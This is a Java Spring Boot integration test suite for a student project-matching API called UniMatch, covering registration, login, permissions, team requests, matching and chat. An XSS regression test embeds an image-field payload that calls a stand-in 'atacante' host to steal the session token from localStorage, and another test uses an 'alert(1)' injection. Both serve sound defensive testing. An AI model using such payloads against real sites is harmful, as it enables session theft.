package com.unimatch;

import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.ObjectMapper;
import com.unimatch.model.Usuario;
import com.unimatch.repository.*;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.http.MediaType;
import org.springframework.test.context.ActiveProfiles;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.ResultActions;
import org.springframework.test.web.servlet.request.MockHttpServletRequestBuilder;
import java.time.LocalDate;
import java.util.HashMap;
import java.util.List;
import java.util.Map;

import static org.assertj.core.api.Assertions.assertThat;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.*;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.*;

/**
 * Pruebas de funcionamiento de punta a punta sobre la API REST (H2 en memoria):
 * autenticación, roles, solicitudes, cupo/autocierre, deshacer rechazo y matching.
 */
@SpringBootTest
@AutoConfigureMockMvc
@ActiveProfiles("test")
class ApiFlowIntegrationTest {

    @Autowired private MockMvc mvc;
    @Autowired private ObjectMapper json;
    @Autowired private UsuarioRepository usuarioRepository;
    @Autowired private ProjectRepository projectRepository;
    @Autowired private SolicitudRepository solicitudRepository;
    @Autowired private MensajeRepository mensajeRepository;
    @Autowired private EvaluacionRepository evaluacionRepository;

    private int matriculaSeq = 0;

    @BeforeEach
    void limpiarBaseDeDatos() {
        evaluacionRepository.deleteAll();
        mensajeRepository.deleteAll();
        solicitudRepository.deleteAll();
        projectRepository.deleteAll();
        usuarioRepository.deleteAll();
    }

    // ---------- Autenticación, registro y perfiles ----------

    @Test
    void registersStudentWithoutSurnamesAndNeverExposesPassword() throws Exception {
        registrar(datosEstudiante("Ana"))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.usuario.nombre").value("Ana"))
                .andExpect(jsonPath("$.usuario.password").doesNotExist())
                .andExpect(jsonPath("$.token").isString());

        String guardada = usuarioRepository.findAll().get(0).getPassword();
        assertThat(guardada).startsWith("$2").isNotEqualTo("Segura#1");
    }

    @Test
    void normalizesExtraSpacesInName() throws Exception {
        registrar(datosEstudiante("  María   José  "))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.usuario.nombre").value("María José"));
    }

    @Test
    void rejectsInvalidRoleAndWrongDomainForRole() throws Exception {
        Map<String, Object> rolInvalido = datosEstudiante("Ana");
        rolInvalido.put("rol", "admin");
        registrar(rolInvalido).andExpect(status().isBadRequest())
                .andExpect(jsonPath("$.message").value("Selecciona un rol válido (Estudiante o Maestro)."));

        Map<String, Object> docenteConCorreoAlumno = datosDocente("Luis", "luis.gp@itsx.edu.mx");
        registrar(docenteConCorreoAlumno).andExpect(status().isBadRequest());

        Map<String, Object> alumnoConCorreoDocente = datosEstudiante("Ana");
        alumnoConCorreoDocente.put("email", "ana@xalapa.tecnm.mx");
        registrar(alumnoConCorreoDocente).andExpect(status().isBadRequest());
    }

    @Test
    void rejectsDuplicateEmail() throws Exception {
        Map<String, Object> datos = datosEstudiante("Ana");
        registrar(datos).andExpect(status().isOk());

        registrar(datos).andExpect(status().isConflict())
                .andExpect(jsonPath("$.message").value("El correo ya está registrado"));
    }

    @Test
    void legacyPlaintextPasswordIsMigratedToBcryptOnLogin() throws Exception {
        usuarioRepository.save(Usuario.builder().nombre("Viejo").email("227o99999@itsx.edu.mx")
                .password("Plano#123").rol(Usuario.ROL_ESTUDIANTE).build());

        mvc.perform(post("/api/auth/login").contentType(MediaType.APPLICATION_JSON)
                .content(json.writeValueAsString(Map.of("email", "227O99999@itsx.edu.mx", "password", "Plano#123"))))
                .andExpect(status().isOk());

        assertThat(usuarioRepository.findByEmail("227o99999@itsx.edu.mx").orElseThrow().getPassword()).startsWith("$2");
    }

    @Test
    void wrongPasswordReturns401WithMessage() throws Exception {
        registrar(datosEstudiante("Ana")).andExpect(status().isOk());
        String email = usuarioRepository.findAll().get(0).getEmail();

        mvc.perform(post("/api/auth/login").contentType(MediaType.APPLICATION_JSON)
                .content(json.writeValueAsString(Map.of("email", email, "password", "Otra#999"))))
                .andExpect(status().isUnauthorized())
                .andExpect(jsonPath("$.message").value("Contraseña incorrecta. Inténtalo de nuevo."));
    }

    @Test
    void forgedLegacyTokenIsRejected() throws Exception {
        Sesion ana = registrarEstudiante("Ana");

        mvc.perform(get("/api/auth/me").header("Authorization", "Bearer mock-jwt-token-" + ana.id))
                .andExpect(status().isUnauthorized());
    }

    @Test
    void usersCanOnlyEditTheirOwnProfile() throws Exception {
        Sesion ana = registrarEstudiante("Ana");
        Sesion beto = registrarEstudiante("Beto");

        mvc.perform(auth(put("/api/usuarios/" + ana.id), beto).content("{\"carrera\":\"Otra\"}"))
                .andExpect(status().isForbidden());
        mvc.perform(auth(put("/api/usuarios/" + ana.id), ana).content("{\"habilidades\":[\"Java\",\"java\",\" \"]}"))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.habilidades.length()").value(1));
    }

    // ---------- Solicitudes ----------

    @Test
    void preventsDuplicateOwnAndTeacherRequests() throws Exception {
        Sesion director = registrarEstudiante("Diana");
        Sesion ana = registrarEstudiante("Ana");
        Sesion profe = registrarDocente("Luis", "luis.gp@xalapa.tecnm.mx");
        long proyecto = crearProyecto(director, 4);

        solicitar(ana, proyecto).andExpect(status().isOk());
        solicitar(ana, proyecto).andExpect(status().isConflict());
        solicitar(director, proyecto).andExpect(status().isBadRequest());
        solicitar(profe, proyecto).andExpect(status().isForbidden());

        assertThat(solicitudRepository.findByProyectoId(proyecto)).hasSize(1);
    }

    @Test
    void checkReportsSentState() throws Exception {
        Sesion director = registrarEstudiante("Diana");
        Sesion ana = registrarEstudiante("Ana");
        long proyecto = crearProyecto(director, 4);
        solicitar(ana, proyecto);

        mvc.perform(auth(get("/api/solicitudes/check?proyectoId=" + proyecto), ana))
                .andExpect(jsonPath("$.existe").value(true))
                .andExpect(jsonPath("$.estado").value("pendiente"));
    }

    @Test
    void onlyDirectorCanRespondAndSeePendingRequests() throws Exception {
        Sesion director = registrarEstudiante("Diana");
        Sesion ana = registrarEstudiante("Ana");
        Sesion intruso = registrarEstudiante("Iván");
        long proyecto = crearProyecto(director, 4);
        long solicitud = idDe(solicitar(ana, proyecto));

        responder(intruso, solicitud, "aceptada").andExpect(status().isForbidden());
        mvc.perform(auth(get("/api/solicitudes/proyecto/" + proyecto + "?estado=pendiente"), intruso))
                .andExpect(status().isForbidden());
        responder(director, solicitud, "aceptada").andExpect(status().isOk());
    }

    @Test
    void undoRejectionReturnsRequestToPending() throws Exception {
        Sesion director = registrarEstudiante("Diana");
        Sesion ana = registrarEstudiante("Ana");
        long proyecto = crearProyecto(director, 4);
        long solicitud = idDe(solicitar(ana, proyecto));

        responder(director, solicitud, "rechazada").andExpect(jsonPath("$.estado").value("rechazada"));
        responder(director, solicitud, "pendiente").andExpect(jsonPath("$.estado").value("pendiente"));
        responder(director, solicitud, "aceptada").andExpect(jsonPath("$.estado").value("aceptada"));
        // Una solicitud aceptada ya no puede "deshacerse" a pendiente
        responder(director, solicitud, "pendiente").andExpect(status().isConflict());
    }

    @Test
    void fillingTheTeamClosesTheCallAndAutoRejectsPending() throws Exception {
        Sesion director = registrarEstudiante("Diana");
        Sesion ana = registrarEstudiante("Ana");
        Sesion beto = registrarEstudiante("Beto");
        Sesion carla = registrarEstudiante("Carla");
        Sesion dani = registrarEstudiante("Dani");
        long proyecto = crearProyecto(director, 3); // director + 2 colaboradores

        long solAna = idDe(solicitar(ana, proyecto));
        long solBeto = idDe(solicitar(beto, proyecto));
        long solCarla = idDe(solicitar(carla, proyecto));

        responder(director, solAna, "aceptada").andExpect(status().isOk());
        assertThat(projectRepository.findById(proyecto).orElseThrow().getConvocatoriaAbierta()).isTrue();
        responder(director, solBeto, "aceptada").andExpect(status().isOk());

        assertThat(projectRepository.findById(proyecto).orElseThrow().getConvocatoriaAbierta()).isFalse();
        assertThat(solicitudRepository.findById(solCarla).orElseThrow().getEstado()).isEqualTo("rechazada");
        solicitar(dani, proyecto).andExpect(status().isBadRequest());
        responder(director, solCarla, "pendiente").andExpect(status().isBadRequest());

        // Ampliar el equipo reabre la convocatoria y permite deshacer el rechazo
        mvc.perform(auth(patch("/api/proyectos/" + proyecto), director).content("{\"tamanoEquipo\":4}"))
                .andExpect(status().isOk());
        assertThat(projectRepository.findById(proyecto).orElseThrow().getConvocatoriaAbierta()).isTrue();
        responder(director, solCarla, "pendiente").andExpect(status().isOk());
    }

    @Test
    void cannotShrinkTeamBelowAcceptedMembers() throws Exception {
        Sesion director = registrarEstudiante("Diana");
        Sesion ana = registrarEstudiante("Ana");
        Sesion beto = registrarEstudiante("Beto");
        long proyecto = crearProyecto(director, 4);
        responder(director, idDe(solicitar(ana, proyecto)), "aceptada");
        responder(director, idDe(solicitar(beto, proyecto)), "aceptada");

        mvc.perform(auth(patch("/api/proyectos/" + proyecto), director).content("{\"tamanoEquipo\":2}"))
                .andExpect(status().isBadRequest());
    }

    @Test
    void onlyDirectorCanEditFinishOrDeleteProject() throws Exception {
        Sesion director = registrarEstudiante("Diana");
        Sesion intruso = registrarEstudiante("Iván");
        long proyecto = crearProyecto(director, 4);

        mvc.perform(auth(patch("/api/proyectos/" + proyecto), intruso).content("{\"tamanoEquipo\":5}"))
                .andExpect(status().isForbidden());
        mvc.perform(auth(put("/api/proyectos/" + proyecto + "/finalizar"), intruso).content("{\"resultadoResumen\":\"x\"}"))
                .andExpect(status().isForbidden());
        mvc.perform(auth(delete("/api/proyectos/" + proyecto), intruso))
                .andExpect(status().isForbidden());
        assertThat(projectRepository.existsById(proyecto)).isTrue();
    }

    @Test
    void onlyTeachersCanJoinAsAdvisorOnce() throws Exception {
        Sesion director = registrarEstudiante("Diana");
        Sesion ana = registrarEstudiante("Ana");
        Sesion profe = registrarDocente("Luis", "luis.gp@xalapa.tecnm.mx");
        Sesion profe2 = registrarDocente("Rosa", "rosa@xalapa.tecnm.mx");
        long proyecto = crearProyecto(director, 4, true, List.of("Java"));

        mvc.perform(auth(post("/api/proyectos/" + proyecto + "/asesor"), ana)).andExpect(status().isForbidden());
        mvc.perform(auth(post("/api/proyectos/" + proyecto + "/asesor"), profe))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.asesorNombre").value("Luis"));
        mvc.perform(auth(post("/api/proyectos/" + proyecto + "/asesor"), profe2)).andExpect(status().isConflict());
    }

    @Test
    void evaluationsRequireDirectorAndAcceptedMemberAndAreUnique() throws Exception {
        Sesion director = registrarEstudiante("Diana");
        Sesion ana = registrarEstudiante("Ana");
        long proyecto = crearProyecto(director, 4);
        responder(director, idDe(solicitar(ana, proyecto)), "aceptada");
        String eval = "{\"proyectoId\":" + proyecto + ",\"evaluadoId\":" + ana.id + ",\"estrellas\":5}";

        mvc.perform(auth(post("/api/evaluaciones"), ana).content(eval)).andExpect(status().isForbidden());
        mvc.perform(auth(post("/api/evaluaciones"), director).content(eval))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.proyectoTitulo").value("Proyecto de prueba"));
        mvc.perform(auth(post("/api/evaluaciones"), director).content(eval)).andExpect(status().isConflict());
    }

    // ---------- Matching ----------

    @Test
    void suggestionsAreUniqueValidAndSortedByMatch() throws Exception {
        Sesion director = registrarEstudiante("Diana");
        Sesion ana = registrarEstudiante("Ana"); // habilidades: Java, SQL
        long javaSql = crearProyecto(director, 4, false, List.of("Java", "SQL"));
        long javaPython = crearProyecto(director, 4, false, List.of("Java", "Python"));
        long rechazado = crearProyecto(director, 4, false, List.of("Java"));
        long propio = crearProyecto(ana, 4, false, List.of("Java"));

        idDe(solicitar(ana, javaPython));
        responder(director, idDe(solicitar(ana, rechazado)), "rechazada");

        JsonNode sugeridos = json.readTree(mvc.perform(auth(get("/api/proyectos/sugeridos"), ana))
                .andExpect(status().isOk()).andReturn().getResponse().getContentAsString());

        assertThat(sugeridos).hasSize(2);
        assertThat(sugeridos.get(0).get("proyecto").get("id").asLong()).isEqualTo(javaSql);
        assertThat(sugeridos.get(0).get("match").asInt()).isEqualTo(100);
        assertThat(sugeridos.get(0).get("solicitudEstado").isNull()).isTrue();
        assertThat(sugeridos.get(1).get("proyecto").get("id").asLong()).isEqualTo(javaPython);
        assertThat(sugeridos.get(1).get("match").asInt()).isEqualTo(50);
        assertThat(sugeridos.get(1).get("solicitudEstado").asText()).isEqualTo("pendiente");
        assertThat(sugeridos.findValues("id").stream().map(JsonNode::asLong)).doesNotContain(rechazado, propio);
    }

    @Test
    void unexpectedInputReturnsJsonErrorMessage() throws Exception {
        Sesion ana = registrarEstudiante("Ana");

        mvc.perform(auth(get("/api/proyectos/999999"), ana))
                .andExpect(status().isNotFound())
                .andExpect(jsonPath("$.message").value("El proyecto no existe."));
        mvc.perform(auth(post("/api/solicitudes"), ana).content("{}"))
                .andExpect(status().isBadRequest())
                .andExpect(jsonPath("$.message").exists());
    }

    // ---------- Chat: imágenes (regresión XSS) ----------

    @Test
    void imageMessageWithInjectedMarkupIsRejectedAndNotStored() throws Exception {
        Sesion ana = registrarEstudiante("Ana");
        Sesion beto = registrarEstudiante("Beto");
        Map<String, Object> msg = Map.of("destinatarioId", beto.id, "tipo", "imagen", "contenido", "Imagen",
                "imagenBase64", "x\" onerror=\"fetch('https://atacante/?t='+localStorage.unimatch_token)");

        mvc.perform(auth(post("/api/chat/mensajes"), ana).content(json.writeValueAsString(msg)))
                .andExpect(status().isBadRequest())
                .andExpect(jsonPath("$.message").value("La imagen no es válida."));

        assertThat(mensajeRepository.count()).isZero();
    }

    @Test
    void validImageIsStoredAndTextMessagesDiscardImageData() throws Exception {
        Sesion ana = registrarEstudiante("Ana");
        Sesion beto = registrarEstudiante("Beto");
        byte[] cabeceraPng = { (byte) 0x89, 'P', 'N', 'G', '\r', '\n', 0x1A, '\n', 0, 0, 0, 0x0D };
        String png = java.util.Base64.getEncoder().encodeToString(cabeceraPng);

        mvc.perform(auth(post("/api/chat/mensajes"), ana).content(json.writeValueAsString(
                Map.of("destinatarioId", beto.id, "tipo", "imagen", "imagenBase64", png))))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.tipo").value("imagen"))
                .andExpect(jsonPath("$.imagenBase64").value(png));

        mvc.perform(auth(post("/api/chat/mensajes"), ana).content(json.writeValueAsString(
                Map.of("destinatarioId", beto.id, "tipo", "texto", "contenido", "Hola",
                        "imagenBase64", "x\" onerror=\"alert(1)"))))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.tipo").value("texto"))
                .andExpect(jsonPath("$.imagenBase64").doesNotExist());
    }

    // ---------- Helpers ----------

    private record Sesion(long id, String token) {
    }

    private Map<String, Object> datosEstudiante(String nombre) {
        String matricula = String.format("227O%05d", ++matriculaSeq);
        Map<String, Object> d = new HashMap<>();
        d.put("nombre", nombre);
        d.put("email", matricula.toLowerCase() + "@itsx.edu.mx");
        d.put("password", "Segura#1");
        d.put("rol", "estudiante");
        d.put("carrera", "Ingeniería en Sistemas Computacionales");
        d.put("semestre", "5");
        d.put("matricula", matricula);
        d.put("habilidades", List.of("Java", "SQL"));
        return d;
    }

    private Map<String, Object> datosDocente(String nombre, String email) {
        Map<String, Object> d = datosEstudiante(nombre);
        d.put("rol", "maestro");
        d.put("email", email);
        d.put("matricula", "EMP" + matriculaSeq);
        return d;
    }

    private ResultActions registrar(Map<String, Object> datos) throws Exception {
        return mvc.perform(post("/api/auth/registro").contentType(MediaType.APPLICATION_JSON)
                .content(json.writeValueAsString(datos)));
    }

    private Sesion sesionDe(ResultActions registro) throws Exception {
        JsonNode body = json.readTree(registro.andExpect(status().isOk()).andReturn().getResponse().getContentAsString());
        return new Sesion(body.get("usuario").get("id").asLong(), body.get("token").asText());
    }

    private Sesion registrarEstudiante(String nombre) throws Exception {
        return sesionDe(registrar(datosEstudiante(nombre)));
    }

    private Sesion registrarDocente(String nombre, String email) throws Exception {
        return sesionDe(registrar(datosDocente(nombre, email)));
    }

    private MockHttpServletRequestBuilder auth(MockHttpServletRequestBuilder req, Sesion s) {
        return req.header("Authorization", "Bearer " + s.token).contentType(MediaType.APPLICATION_JSON);
    }

    private long crearProyecto(Sesion director, int tamano) throws Exception {
        return crearProyecto(director, tamano, false, List.of("Java"));
    }

    private long crearProyecto(Sesion director, int tamano, boolean necesitaAsesor, List<String> habilidades) throws Exception {
        Map<String, Object> p = new HashMap<>();
        p.put("titulo", "Proyecto de prueba");
        p.put("descripcion", "Descripción suficientemente larga");
        p.put("area", "Sistemas Computacionales");
        p.put("tamanoEquipo", tamano);
        p.put("fechaLimite", LocalDate.now().plusDays(30).toString());
        p.put("habilidadesReq", habilidades);
        p.put("necesitaAsesor", necesitaAsesor);
        return idDe(mvc.perform(auth(post("/api/proyectos"), director).content(json.writeValueAsString(p)))
                .andExpect(status().isOk()));
    }

    private ResultActions solicitar(Sesion s, long proyecto) throws Exception {
        return mvc.perform(auth(post("/api/solicitudes"), s).content("{\"proyectoId\":" + proyecto + "}"));
    }

    private ResultActions responder(Sesion s, long solicitud, String estado) throws Exception {
        return mvc.perform(auth(put("/api/solicitudes/" + solicitud), s).content("{\"estado\":\"" + estado + "\"}"));
    }

    private long idDe(ResultActions r) throws Exception {
        return json.readTree(r.andReturn().getResponse().getContentAsString()).get("id").asLong();
    }
}
